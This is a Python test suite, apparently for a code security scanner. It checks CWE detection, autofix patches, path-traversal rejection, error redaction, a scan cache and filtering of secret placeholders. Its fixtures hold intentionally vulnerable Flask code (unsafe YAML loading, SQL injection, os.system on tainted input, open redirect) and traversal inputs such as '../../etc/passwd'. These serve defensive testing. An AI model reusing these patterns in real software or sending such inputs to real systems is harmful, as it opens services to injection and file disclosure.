            headers={"X-GitHub-Event": "pull_request", "X-Hub-Signature-256": self._sign(vuln_payload)},
            content_type="application/json",
        )
        self.assertEqual(r_vuln.status_code, 200)
        vuln_json = r_vuln.get_json()
        self.assertEqual(vuln_json["action_taken"], "commented_on_pr")
        self.assertGreaterEqual(vuln_json["findings_count"], 2)
        self.assertEqual(vuln_json["findings"][0]["exposure"], "EXPOSED_PUBLIC_ROUTE")
        self.assertTrue(vuln_json["fix_generated"])
        comment_body = vuln_json["comment_body"]
        self.assertIn("[EXPOSED_PUBLIC_ROUTE]", comment_body)
        self.assertIn("[INTERNAL_NON_WEB]", comment_body)
        self.assertLess(comment_body.index("[EXPOSED_PUBLIC_ROUTE]"), comment_body.index("[INTERNAL_NON_WEB]"))
        self.assertIn("yaml.safe_load", comment_body)


class TestV422Step4ApiAndWheelReadiness(unittest.TestCase):
    """v4.2.2 Step 4: FastAPI TestClient security & Cython closed-wheel readiness tests."""

    def setUp(self):
        from unittest.mock import patch
        from fastapi.testclient import TestClient
        from sqlalchemy import create_engine
        from sqlalchemy.orm import sessionmaker
        from sqlalchemy.pool import StaticPool
        import app as tcs_app

        self.tcs_app = tcs_app
        self.mem_engine = create_engine(
            "sqlite:///:memory:",
            connect_args={"check_same_thread": False},
            poolclass=StaticPool,
        )
        tcs_app.Base.metadata.create_all(bind=self.mem_engine)
        self.MemSession = sessionmaker(autocommit=False, autoflush=False, bind=self.mem_engine)

        db = self.MemSession()
        try:
            u = tcs_app.User(
                email="sec_test@example.org",
                password_hash="not-a-real-hash",
                is_premium=True,
                api_key="tcs_test_api_key_step4",
                scan_count=0,
            )
            db.add(u)
            db.commit()
        finally:
            db.close()

        self._patches = [
            patch.object(tcs_app, "SessionLocal", self.MemSession),
            patch.object(
                tcs_app,
                "get_cached_or_generate_ai",
                lambda code, prompt, is_fix=False, db=None, user_id=None, existing_job_id=None: (
                    "Mocked deterministic offline analysis"
                ),
            ),
        ]
        for p in self._patches:
            p.start()

        async def _fake_user_email(authorization=None):
            return "sec_test@example.org"

        self._orig_get_email = tcs_app.get_current_user_email
        tcs_app.get_current_user_email = _fake_user_email
        self.client = TestClient(tcs_app.app, raise_server_exceptions=False)

    def tearDown(self):
        self.tcs_app.get_current_user_email = self._orig_get_email
        for p in reversed(self._patches):
            p.stop()
        self.mem_engine.dispose()
        gc.collect()

    def test_cicd_scan_exposure_autofix_traversal_and_error_redaction(self):
        # 0. /dashboard returns HTTP 200
        self.assertEqual(self.client.get("/dashboard").status_code, 200)

        # 1. Path traversal / out-of-root filenames MUST return 400
        for bad_path in ("../../etc/passwd", "/etc/shadow", r"C:\Windows\win.ini", "src/../../evil.py"):
            r_bad = self.client.post(
                "/api/cicd/scan",
                headers={"X-API-Key": "tcs_test_api_key_step4"},
                json={"code": "x = 1\n", "filename": bad_path},
            )
            self.assertEqual(r_bad.status_code, 400, f"Expected 400 for {bad_path}")

        # 2. Malformed / empty input -> 400 without traceback leak
        r_empty = self.client.post(
            "/api/cicd/scan",
            headers={"X-API-Key": "tcs_test_api_key_step4"},
            json={"code": "   ", "filename": "ok.py"},
        )
        self.assertEqual(r_empty.status_code, 400)
        self.assertNotIn("Traceback", r_empty.text)

        # 3. Valid public-route scan includes exposure & AST-validated autofix + temp cleanup
        created_dirs = []
        orig_mkdtemp = tempfile.mkdtemp

        def _tracking_mkdtemp(*args, **kwargs):
            d = orig_mkdtemp(*args, **kwargs)
            created_dirs.append(Path(d))
            return d

        orig_app_mkdtemp = self.tcs_app.tempfile.mkdtemp
        self.tcs_app.tempfile.mkdtemp = _tracking_mkdtemp
        try:
            vuln_src = (
                "import yaml\n"
                "from flask import Flask, request\n"
                "app = Flask(__name__)\n"
                "@app.post('/import')\n"
                "def import_cfg():\n"
                "    cfg = request.args.get('cfg')\n"
                "    return str(yaml.load(cfg))\n"
            )
            r_ok = self.client.post(
                "/api/cicd/scan",
                headers={"X-API-Key": "tcs_test_api_key_step4"},
                json={"code": vuln_src, "filename": "api/routes.py"},
            )
        finally:
            self.tcs_app.tempfile.mkdtemp = orig_app_mkdtemp

        self.assertEqual(r_ok.status_code, 200)
        body = r_ok.json()
        self.assertTrue(body["vulnerabilities_found"])
        self.assertEqual(body["top_exposure"], "EXPOSED_PUBLIC_ROUTE")
        self.assertGreaterEqual(len(body["autofix_patches"]), 1)
        self.assertIn("yaml.safe_load", body["autofix_patches"][0]["autofix"]["replacement_text"])
        self.assertTrue(created_dirs and all(not d.exists() for d in created_dirs))

        # 4. Internal exception must NOT leak internal error string or stack trace
        from unittest.mock import patch

        with patch.object(self.tcs_app, "execute_tcs_ast_scan", side_effect=RuntimeError("SENSITIVE_INTERNAL_DSN_SECRET")):
            r_500 = self.client.post(
                "/api/cicd/scan",
                headers={"X-API-Key": "tcs_test_api_key_step4"},
                json={"code": "x = 1\n", "filename": "ok.py"},
            )
        self.assertEqual(r_500.status_code, 500)
        self.assertNotIn("SENSITIVE_INTERNAL_DSN_SECRET", r_500.text)
        self.assertNotIn("Traceback", r_500.text)

    def test_fix_code_exposure_traversal_deterministic_fallback_and_500_redaction(self):
        # 1. Path traversal in filename -> 400
        r_trav = self.client.post(
            "/api/fix-code",
            headers={"Authorization": "Bearer dummy_jwt", "X-Master-Key": "AYUSH-ADMIN-666"},
            json={"code": "x = 1\n", "filename": "../outside.py"},
        )
        self.assertEqual(r_trav.status_code, 400)

        # 2. Empty code -> 400
        r_empty = self.client.post(
            "/api/fix-code",
            headers={"Authorization": "Bearer dummy_jwt", "X-Master-Key": "AYUSH-ADMIN-666"},
            json={"code": "  ", "filename": "app.py"},
        )
        self.assertEqual(r_empty.status_code, 400)

        # 3. Deterministic AST fallback heals public-route CWE-502 & returns exposure + patches
        vuln_src = (
            "import yaml\n"
            "from flask import Flask, request\n"
            "app = Flask(__name__)\n"
            "@app.post('/import')\n"
            "def import_cfg():\n"
            "    cfg = request.args.get('cfg')\n"
            "    return str(yaml.load(cfg))\n"
        )
        r_fix = self.client.post(
            "/api/fix-code",
            headers={"Authorization": "Bearer dummy_jwt", "X-Master-Key": "AYUSH-ADMIN-666"},
            json={"code": vuln_src, "filename": "routes.py"},
        )
        self.assertEqual(r_fix.status_code, 200)
        fix_json = r_fix.json()
        self.assertTrue(fix_json["roundtrip_validated"])
        self.assertEqual(fix_json["exposure"], "EXPOSED_PUBLIC_ROUTE")
        self.assertIn("yaml.safe_load", fix_json["fixed_code"])
        self.assertGreaterEqual(len(fix_json["autofix_patches"]), 1)

        # 4. Internal exception must return 500 without leaking raw exception message
        from unittest.mock import patch

        with patch.object(self.tcs_app.SecretVault, "redact", side_effect=RuntimeError("RAW_INTERNAL_TOKEN_LEAK")):
            r_err = self.client.post(
                "/api/fix-code",
                headers={"Authorization": "Bearer dummy_jwt", "X-Master-Key": "AYUSH-ADMIN-666"},
                json={"code": "x = 1\n", "filename": "ok.py"},
            )
        self.assertEqual(r_err.status_code, 500)
        self.assertNotIn("RAW_INTERNAL_TOKEN_LEAK", r_err.text)
        self.assertNotIn("Traceback", r_err.text)

    def test_cython_closed_wheel_readiness_dryrun(self):
        import ast
        try:
            import tomllib
        except ModuleNotFoundError:
            import tomli as tomllib

        meta = tomllib.loads((ROOT / "pyproject.toml").read_text(encoding="utf-8"))
        py_modules = list(meta["tool"]["setuptools"]["py-modules"])
        packages = list(meta["tool"]["setuptools"]["packages"])
        self.assertIn("sarif_adapter", py_modules)
        self.assertIn("remediation", packages)
        self.assertNotIn("compliance_engine", packages)
        self.assertNotIn("github_app_integration", packages)

        checked = []
        for mod in py_modules:
            src_path = ROOT / f"{mod}.py"
            self.assertTrue(src_path.is_file(), f"Missing py-module {src_path}")
            code = src_path.read_text(encoding="utf-8")
            ast.parse(code, filename=str(src_path))
            compile(code, str(src_path), "exec")
            checked.append(src_path.name)

        for pkg in packages:
            pkg_dir = ROOT / Path(*pkg.split("."))
            for pyf in sorted(pkg_dir.glob("*.py")):
                code = pyf.read_text(encoding="utf-8")
                ast.parse(code, filename=str(pyf))
                compile(code, str(pyf), "exec")
                checked.append(pyf.relative_to(ROOT).as_posix())

        self.assertIn("sarif_adapter.py", checked)
        self.assertIn("remediation/cwe79_xss.py", checked)
        for extra in ("compliance_engine/auditor.py", "github_app_integration/pr_bot.py"):
            p = ROOT / extra
            compile(p.read_text(encoding="utf-8"), str(p), "exec")

    def test_cli_version_flag_and_sarif_codeflows_with_exposure(self):
        import contextlib
        import io
        import subprocess
        import cli

        expected_ver = cli._resolve_cli_version()
        self.assertTrue(expected_ver)

        # 1. Verify top-level -V / --version via cli.main (timecs entry point) and subprocess
        for flag in ("-V", "--version"):
            buf = io.StringIO()
            with contextlib.redirect_stdout(buf):
                with self.assertRaises(SystemExit) as cm:
                    cli.main([flag])
            self.assertEqual(cm.exception.code, 0)
            self.assertIn(expected_ver, buf.getvalue())

            proc = subprocess.run(
                [sys.executable, "cli.py", flag],
                cwd=ROOT,
                capture_output=True,
                text=True,
                encoding="utf-8",
            )
            self.assertEqual(proc.returncode, 0, proc.stderr)
            self.assertIn(expected_ver, proc.stdout + proc.stderr)

        # 2. Verify cli.py scan --sarif emits valid codeFlows + properties.exposure while keeping exact sink locations
        with tempfile.TemporaryDirectory() as tmpdir:
            tmp = Path(tmpdir)
            app_py = tmp / "routes_app.py"
            sarif_out = tmp / "out.sarif"
            app_py.write_text(
                "import sqlite3\n"
                "from flask import Flask, request\n"
                "app = Flask(__name__)\n"
                "@app.get('/public')\n"
                "def public_ep():\n"
                "    uid = request.args.get('uid')\n"
                "    q = f'SELECT * FROM users WHERE id = {uid}'\n"
                "    return sqlite3.connect(':memory:').cursor().execute(q)\n",
                encoding="utf-8",
            )
            scan_proc = subprocess.run(
                [sys.executable, "cli.py", "scan", str(app_py), "--format", "json", "--sarif", str(sarif_out)],
                cwd=ROOT,
                capture_output=True,
                text=True,
                encoding="utf-8",
            )
            self.assertEqual(scan_proc.returncode, 1, scan_proc.stderr)
            self.assertTrue(sarif_out.is_file())
            doc = json.loads(sarif_out.read_text(encoding="utf-8"))
            self.assertEqual(doc["version"], "2.1.0")
            results = doc["runs"][0]["results"]
            self.assertEqual(len(results), 1)
            res = results[0]
            self.assertEqual(res["ruleId"], "CWE-89")
            self.assertEqual(res["locations"][0]["physicalLocation"]["region"]["startLine"], 8)
            self.assertEqual(res["properties"]["exposure"], "EXPOSED_PUBLIC_ROUTE")
            code_flows = res.get("codeFlows", [])
            self.assertTrue(code_flows, "Expected SARIF codeFlows from cli.py --sarif")
            thread_locs = code_flows[0]["threadFlows"][0]["locations"]
            self.assertGreaterEqual(len(thread_locs), 2)
            self.assertEqual(thread_locs[-1]["location"]["physicalLocation"]["region"]["startLine"], 8)


class TestV423Step1ScanCacheAndFpPruning(unittest.TestCase):
    """v4.2.3 Steps 1-2: Bounded SQLite scan cache, cross-file import hashing, and pure-AST/secret FP pruning."""

    def setUp(self):
        self._cache_tmpdir = tempfile.TemporaryDirectory()
        self._prev_cache_dir = os.environ.get("TIMECS_CACHE_DIR")
        os.environ["TIMECS_CACHE_DIR"] = self._cache_tmpdir.name

    def tearDown(self):
        if self._prev_cache_dir is None:
            os.environ.pop("TIMECS_CACHE_DIR", None)
        else:
            os.environ["TIMECS_CACHE_DIR"] = self._prev_cache_dir
        self._cache_tmpdir.cleanup()
        gc.collect()

    def test_scan_cache_hit_speedup_parity_and_flags(self):
        import contextlib
        import io
        import time
        import cli

        cache_dir = Path(self._cache_tmpdir.name)
        expected_db = cache_dir / "scan_cache.db"

        with tempfile.TemporaryDirectory() as tmpdir:
            tmp = Path(tmpdir)
            target = tmp / "app.py"
            target.write_text(
                "import sqlite3\n"
                "from flask import Flask, request\n"
                "app = Flask(__name__)\n"
                "@app.get('/public')\n"
                "def public_ep():\n"
                "    uid = request.args.get('uid')\n"
                "    q = f'SELECT * FROM users WHERE id = {uid}'\n"
                "    return sqlite3.connect(':memory:').cursor().execute(q)\n",
                encoding="utf-8",
            )
            orig_cwd = Path.cwd()
            try:
                os.chdir(tmp)
                # Verify --no-cache and --clear-cache appear in scan --help
                help_buf = io.StringIO()
                with contextlib.redirect_stdout(help_buf):
                    with self.assertRaises(SystemExit) as cm:
                        cli.main(["scan", "--help"])
                self.assertEqual(cm.exception.code, 0)
                self.assertIn("--no-cache", help_buf.getvalue())
                self.assertIn("--clear-cache", help_buf.getvalue())

                # Cold scan populates TIMECS_CACHE_DIR/scan_cache.db and writes ZERO files in target dir
                t0 = time.perf_counter()
                out1 = io.StringIO()
                with contextlib.redirect_stdout(out1):
                    rc1 = cli.main(["scan", "app.py", "--format", "json"])
                cold_s = time.perf_counter() - t0
                payload1 = json.loads(out1.getvalue())

                self.assertTrue(expected_db.is_file())
                self.assertEqual([p.name for p in tmp.iterdir()], ["app.py"])
                self.assertEqual(rc1, 1)

                # Warm cache hit produces identical findings & exposure faster
                t1 = time.perf_counter()
                out2 = io.StringIO()
                with contextlib.redirect_stdout(out2):
                    rc2 = cli.main(["scan", "app.py", "--format", "json"])
                warm_s = time.perf_counter() - t1
                payload2 = json.loads(out2.getvalue())

                self.assertEqual(rc2, rc1)
                self.assertEqual(payload2["execution_mode"], "cached")
                self.assertEqual(payload2["findings"], payload1["findings"])
                self.assertLess(warm_s, cold_s, f"Expected cache hit ({warm_s:.4f}s) < cold ({cold_s:.4f}s)")

                # --no-cache bypasses cache
                out3 = io.StringIO()
                with contextlib.redirect_stdout(out3):
                    rc3 = cli.main(["scan", "app.py", "--format", "json", "--no-cache"])
                payload3 = json.loads(out3.getvalue())
                self.assertEqual(rc3, rc1)
                self.assertNotEqual(payload3["execution_mode"], "cached")
                self.assertEqual(payload3["findings"], payload1["findings"])

                # --clear-cache clears prior cache before scanning
                out4 = io.StringIO()
                with contextlib.redirect_stdout(out4):
                    rc4 = cli.main(["scan", "app.py", "--format", "json", "--clear-cache"])
                payload4 = json.loads(out4.getvalue())
                self.assertEqual(rc4, rc1)
                self.assertNotEqual(payload4["execution_mode"], "cached")
                self.assertEqual(payload4["findings"], payload1["findings"])
                self.assertEqual([p.name for p in tmp.iterdir()], ["app.py"])
            finally:
                os.chdir(orig_cwd)

    def test_scan_cache_cross_file_invalidation_and_lru_bound(self):
        import contextlib
        import io
        import sqlite3
        import cli
        from scan_cache import ScanCache, compute_cache_key

        with tempfile.TemporaryDirectory() as tmpdir:
            proj = Path(tmpdir)
            a_py = proj / "A.py"
            b_py = proj / "B.py"
            a_src = (
                "from flask import Flask, request\n"
                "from B import helper\n"
                "app = Flask(__name__)\n"
                "@app.get('/run')\n"
                "def run_ep():\n"
                "    val = request.args.get('cmd')\n"
                "    return helper(val)\n"
            )
            b_safe = "def helper(val):\n    return 'ok'\n"
            a_py.write_text(a_src, encoding="utf-8")
            b_py.write_text(b_safe, encoding="utf-8")

            # 1. Cold scan (safe B.py -> clean)
            out1 = io.StringIO()
            with contextlib.redirect_stdout(out1):
                rc1 = cli.main(["scan", str(proj), "--format", "json"])
            p1 = json.loads(out1.getvalue())
            self.assertEqual(rc1, 0)
            self.assertEqual(p1["findings"], [])

            # 2. Warm scan hits cache
            out2 = io.StringIO()
            with contextlib.redirect_stdout(out2):
                rc2 = cli.main(["scan", str(proj), "--format", "json"])
            p2 = json.loads(out2.getvalue())
            self.assertEqual(rc2, 0)
            self.assertEqual(p2["execution_mode"], "cached")

            # Record A.py's cache key before modifying B.py
            deps_before = cli._local_import_dep_hashes({"A.py": a_src, "B.py": b_safe}, proj)
            key_before = compute_cache_key(a_src.encode("utf-8"), "opt", "4.2.2", "python", "A.py", deps_before["A.py"])

            # 3. Modify ONLY imported B.py to introduce a cross-file CWE-78 sink
            b_vuln = "import os\ndef helper(val):\n    os.system(val)\n    return 'ok'\n"
            b_py.write_text(b_vuln, encoding="utf-8")
            deps_after = cli._local_import_dep_hashes({"A.py": a_src, "B.py": b_vuln}, proj)
            key_after = compute_cache_key(a_src.encode("utf-8"), "opt", "4.2.2", "python", "A.py", deps_after["A.py"])
            self.assertNotEqual(key_before, key_after)

            out3 = io.StringIO()
            with contextlib.redirect_stdout(out3):
                rc3 = cli.main(["scan", str(proj), "--format", "json"])
            p3 = json.loads(out3.getvalue())
            self.assertEqual(rc3, 1)
            self.assertNotEqual(p3["execution_mode"], "cached")
            self.assertIn("CWE-78", {f["cwe"] for f in p3["findings"]})

            # 4. LRU max_entries trim keeps most-recently-accessed entries
            lru_db = Path(self._cache_tmpdir.name) / "lru_test.db"
            lru = ScanCache(cache_path=lru_db, max_entries=3)
            for k in ("k1", "k2", "k3"):
                lru.set(k, {"findings": [{"k": k}]})
            lru.save()
            self.assertIsNotNone(lru.get("k1"))  # refresh k1 -> k2 becomes oldest
            lru.set("k4", {"findings": [{"k": "k4"}]})
            lru.save()

            self.assertIsNotNone(lru.get("k1"))
            self.assertIsNone(lru.get("k2"))
            self.assertIsNotNone(lru.get("k3"))
            self.assertIsNotNone(lru.get("k4"))
            lru.close()

            conn = sqlite3.connect(str(lru_db))
            try:
                total_rows = conn.execute("SELECT COUNT(*) FROM scan_cache").fetchone()[0]
            finally:
                conn.close()
            self.assertEqual(total_rows, 3)

    def test_constant_literal_allowlist_guard_and_zero_fn_dynamic_list(self):
        # 1. Safe constant literal allowlist in `if role in ("user", "guest"):` suppresses FP
        safe_if = (
            "import sqlite3\n"
            "from flask import Flask, request\n"
            "app = Flask(__name__)\n"
            "@app.get('/users')\n"
            "def list_users():\n"
            "    role = request.args.get('role')\n"
            "    if role in ('user', 'guest'):\n"
            "        return sqlite3.connect(':memory:').cursor().execute(f\"SELECT * FROM u WHERE role = '{role}'\")\n"
            "    return 'denied', 403\n"
        )
        self.assertNotIn("CWE-89", _cwes_in_tracker(safe_if, "allow_if.py"))

        # 2. Safe constant literal set + early-exit `if role not in {"user", "guest"}: raise` suppresses FP
        safe_early = (
            "import sqlite3\n"
            "from flask import Flask, request\n"
            "app = Flask(__name__)\n"
            "@app.get('/users')\n"
            "def list_users_early():\n"
            "    role = request.args.get('role')\n"
            "    if role not in {'user', 'guest'}:\n"
            "        raise ValueError('invalid role')\n"
            "    return sqlite3.connect(':memory:').cursor().execute(f\"SELECT * FROM u WHERE role = '{role}'\")\n"
        )
        self.assertNotIn("CWE-89", _cwes_in_tracker(safe_early, "allow_early.py"))

        # 3. 0-FN Lock: non-literal dynamic collection MUST still catch CWE-89
        vuln_dynamic = (
            "import sqlite3\n"
            "from flask import Flask, request\n"
            "app = Flask(__name__)\n"
            "@app.get('/users')\n"
            "def list_users_dyn(dynamic_roles):\n"
            "    role = request.args.get('role')\n"
            "    if role in dynamic_roles:\n"
            "        return sqlite3.connect(':memory:').cursor().execute(f\"SELECT * FROM u WHERE role = '{role}'\")\n"
            "    return 'denied', 403\n"
        )
        self.assertIn("CWE-89", _cwes_in_tracker(vuln_dynamic, "dyn_list.py"))

    def test_safe_relative_redirect_guard_and_zero_fn_unguarded(self):
        # 1. `if url.startswith("/") and not url.startswith("//"):` suppresses CWE-601
        safe_if = (
            "from flask import Flask, request, redirect\n"
            "app = Flask(__name__)\n"
            "@app.get('/go')\n"
            "def go():\n"
            "    url = request.args.get('next', '/')\n"
            "    if url.startswith('/') and not url.startswith('//'):\n"
            "        return redirect(url)\n"
            "    return redirect('/')\n"
        )
        self.assertNotIn("CWE-601", _cwes_in_tracker(safe_if, "redir_safe.py"))

        # 2. Early-exit `if not url.startswith("/") or url.startswith(("//", "/\\")): abort(400)` suppresses CWE-601
        safe_early = (
            "from flask import Flask, request, redirect, abort\n"
            "app = Flask(__name__)\n"
            "@app.get('/go2')\n"
            "def go2():\n"
            "    url = request.args.get('next', '/')\n"
            "    if not url.startswith('/') or url.startswith(('//', '/\\\\')):\n"
            "        abort(400)\n"
            "    return redirect(url)\n"
        )
        self.assertNotIn("CWE-601", _cwes_in_tracker(safe_early, "redir_early.py"))

        # 3. 0-FN Lock: unguarded redirect(url) stays caught
        vuln_redir = (
            "from flask import Flask, request, redirect\n"
            "app = Flask(__name__)\n"
            "@app.get('/go3')\n"
            "def go3():\n"
            "    url = request.args.get('next', '/')\n"
            "    return redirect(url)\n"
        )
        self.assertIn("CWE-601", _cwes_in_tracker(vuln_redir, "redir_vuln.py"))

    def test_secret_placeholder_entropy_filter_preserves_real_tokens(self):
        from secret_filters import FilterConfig, filter_findings
        from secret_scanner import SecretFinding

        cfg = FilterConfig()
        placeholders = [
            SecretFinding(
                secret_type="hardcoded_credential_variable",
                masked_value="your_api_key_placeholder_12345",
                file="src/settings.py",
                line_number=10,
                column_start=1,
                column_end=35,
                confidence="HIGH",
                detector="ast_heuristic",
                context='API_KEY = "your_api_key_placeholder_12345"',
                proof_type="ENTROPY",
            ),
            SecretFinding(
                secret_type="generic_secret",
                masked_value="changeme_token_987654",
                file="src/settings.py",
                line_number=11,
                column_start=1,
                column_end=25,
                confidence="HIGH",
                detector="entropy",
                context='TOKEN = "changeme_token_987654"',
                proof_type="ENTROPY",
            ),
            SecretFinding(
                secret_type="generic_secret",
                masked_value="aaaaaaaaaaaaaaaaaaaa",
                file="src/settings.py",
                line_number=12,
                column_start=1,
                column_end=25,
                confidence="HIGH",
                detector="entropy",
                context='KEY = "aaaaaaaaaaaaaaaaaaaa"',
                proof_type="ENTROPY",
            ),
        ]
        self.assertEqual(filter_findings(placeholders, file_path="src/settings.py", config=cfg), [])

        real_findings = [
            SecretFinding(
                secret_type="aws_access_key",
                masked_value="AKIA************PROD",
                file="src/settings.py",
                line_number=20,
                column_start=1,
                column_end=25,
                confidence="HIGH",
                detector="aws_access_key",
                context='AWS_KEY = "AKIA************PROD"',
                proof_type="PATTERN_MATCH",
            ),
            SecretFinding(
                secret_type="github_token",
                masked_value="ghp_********************************1234",
                file="src/settings.py",
                line_number=21,
                column_start=1,
                column_end=45,
                confidence="HIGH",
                detector="github_token",
                context='GH_TOKEN = "ghp_********************************1234"',
                proof_type="PATTERN_MATCH",
            ),
            SecretFinding(
                secret_type="openai_api_key",
                masked_value="sk-proj-****************************abcd",
                file="src/settings.py",
                line_number=22,
                column_start=1,
                column_end=45,
                confidence="HIGH",
                detector="openai_api_key",
                context='OPENAI = "sk-proj-****************************abcd"',
                proof_type="PATTERN_MATCH",
            ),
            SecretFinding(
                secret_type="private_key",
                masked_value="-----BEGIN RSA PRIVATE KEY-----****",
                file="src/settings.py",
                line_number=23,
                column_start=1,
                column_end=40,
                confidence="HIGH",
                detector="private_key",
                context='PRIV = "-----BEGIN RSA PRIVATE KEY-----****"',
                proof_type="PATTERN_MATCH",
            ),
        ]
        retained = filter_findings(real_findings, file_path="src/settings.py", config=cfg)
        self.assertEqual([f.secret_type for f in retained], ["aws_access_key", "github_token", "openai_api_key", "private_key"])


if __name__ == "__main__":
    unittest.main()


class TestCleartextProtocolConsolidation(unittest.TestCase):
    def test_cwe319_cwe937_same_line_dedup_and_sca_isolation(self):
        code_findings = [
            {"file": "homeassistant/components/denon/media_player.py", "line": 159, "cwe": "CWE-319", "severity": "HIGH", "confidence": "HIGH", "message": "CWE-319: INSECURE_TELNET"},
            {"file": "homeassistant/components/denon/media_player.py", "line": 159, "cwe": "CWE-937", "severity": "MEDIUM", "confidence": "HIGH", "message": "CWE-937: DEPRECATED_INSECURE_PROTOCOL"},
        ]
        out = consolidate_findings(code_findings)
        self.assertEqual(len(out), 1)
        self.assertEqual(out[0]["cwe"], "CWE-319")
        self.assertEqual(out[0]["consolidated_from"], ["CWE-937@159"])
        sca_findings = [
            {"file": "pyproject.toml", "line": 52, "cwe": "CWE-319", "category": "SCA", "severity": "HIGH", "confidence": "HIGH", "message": "CWE-319: pkg ==1.0 allows only versions below the fix"},
            {"file": "pyproject.toml", "line": 52, "cwe": "CWE-937", "category": "SCA", "severity": "HIGH", "confidence": "HIGH", "message": "CWE-937: pkg ==1.0 allows only versions below the fix"},
        ]
        self.assertEqual(len(consolidate_findings(sca_findings)), 2)


class TestCrossModuleRequiresAuthGuard(unittest.TestCase):
    def test_cross_module_ha_view_guarded_but_opt_out_stays_loud(self):
        files = {
            "app/base.py": "class HomeAssistantView:\n    requires_auth = True\nclass StreamView(HomeAssistantView):\n    pass\n",
            "app/hls.py": "from app.base import StreamView\nclass HlsView(StreamView):\n    async def get(self, request, stream_id):\n        return Item.objects.get(id=stream_id)\n",
            "app/public.py": "from app.base import HomeAssistantView\nclass PublicWebhookView(HomeAssistantView):\n    requires_auth = False\n    async def get(self, request, item_id):\n        return Item.objects.get(id=item_id)\n",
        }
        tracker = TaintTracker(files=files)
        _sources, sinks, _edges = tracker.analyze()
        cwe862_files = {s.location.file for s in sinks if (s.metadata or {}).get("cwe") == "CWE-862"}
        self.assertNotIn("app/hls.py", cwe862_files)
        self.assertIn("app/public.py", cwe862_files)


class TestXmlUnsafeParseConsolidation(unittest.TestCase):
    def test_cwe611_cwe776_same_line_dedup_and_zero_fn_guards(self):
        paired=[
            {"file": "addons/attachment_indexation/models/ir_attachment.py", "line": 47, "cwe": "CWE-611", "severity": "HIGH", "confidence": "HIGH", "message": "CWE-611: dom.minidom.parseString"},
            {"file": "addons/attachment_indexation/models/ir_attachment.py", "line": 47, "cwe": "CWE-776", "severity": "MEDIUM", "confidence": "HIGH", "message": "CWE-776: XML_ENTITY_EXPANSION"},
        ]
        out=consolidate_findings(paired)
        self.assertEqual(len(out), 1)
        self.assertEqual(out[0]["cwe"], "CWE-611")
        self.assertEqual(out[0]["consolidated_from"], ["CWE-776@47"])
        solo_776=[{"file": "app/xml_bomb.py", "line": 12, "cwe": "CWE-776", "severity": "MEDIUM", "confidence": "HIGH", "message": "CWE-776: XML_ENTITY_EXPANSION"}]
        self.assertEqual(len(consolidate_findings(solo_776)), 1)
        distinct_logs=[
            {"file": "addons/google_recaptcha/models/ir_http.py", "line": 103, "cwe": "CWE-117", "severity": "MEDIUM", "confidence": "HIGH", "message": "CWE-117: log"},
            {"file": "addons/google_recaptcha/models/ir_http.py", "line": 103, "cwe": "CWE-532", "severity": "MEDIUM", "confidence": "HIGH", "message": "CWE-532: secret"},
        ]
        self.assertEqual(len(consolidate_findings(distinct_logs)), 2)
        sca_xml=[
            {"file": "pyproject.toml", "line": 10, "cwe": "CWE-611", "category": "SCA", "severity": "HIGH", "confidence": "HIGH", "message": "CWE-611: xml pkg"},
            {"file": "pyproject.toml", "line": 10, "cwe": "CWE-776", "category": "SCA", "severity": "HIGH", "confidence": "HIGH", "message": "CWE-776: xml pkg"},
        ]
        self.assertEqual(len(consolidate_findings(sca_xml)), 2)


class TestNestedSqlAlchemyTextDedup(unittest.TestCase):
    def test_multiline_nested_text_dedup_and_zero_fn_standalone(self):
        files = {
            "app/nested.py": "from sqlalchemy import text\ndef f(session, uid):\n    session.execute(\n        text(f'SELECT * FROM u WHERE id = {uid}')\n    )\n",
            "app/wrapper.py": "from sqlalchemy import text\ndef g(uid):\n    custom_runner(\n        text(f'SELECT * FROM u WHERE id = {uid}')\n    )\n",
            "app/separate.py": "from sqlalchemy import text\ndef h(session, uid):\n    session.execute('SELECT 1')\n    q = text(f'SELECT * FROM u WHERE id = {uid}')\n    return q\n",
        }
        tracker = TaintTracker(files=files)
        _sources, sinks, _edges = tracker.analyze()
        by_file = {}
        for s_node in sinks:
            if (s_node.metadata or {}).get("cwe") == "CWE-89":
                by_file.setdefault(s_node.location.file, []).append(s_node.location.line_start)
        self.assertEqual(len(by_file.get("app/nested.py", [])), 1)
        self.assertEqual(len(by_file.get("app/wrapper.py", [])), 1)
        self.assertEqual(len(by_file.get("app/separate.py", [])), 1)
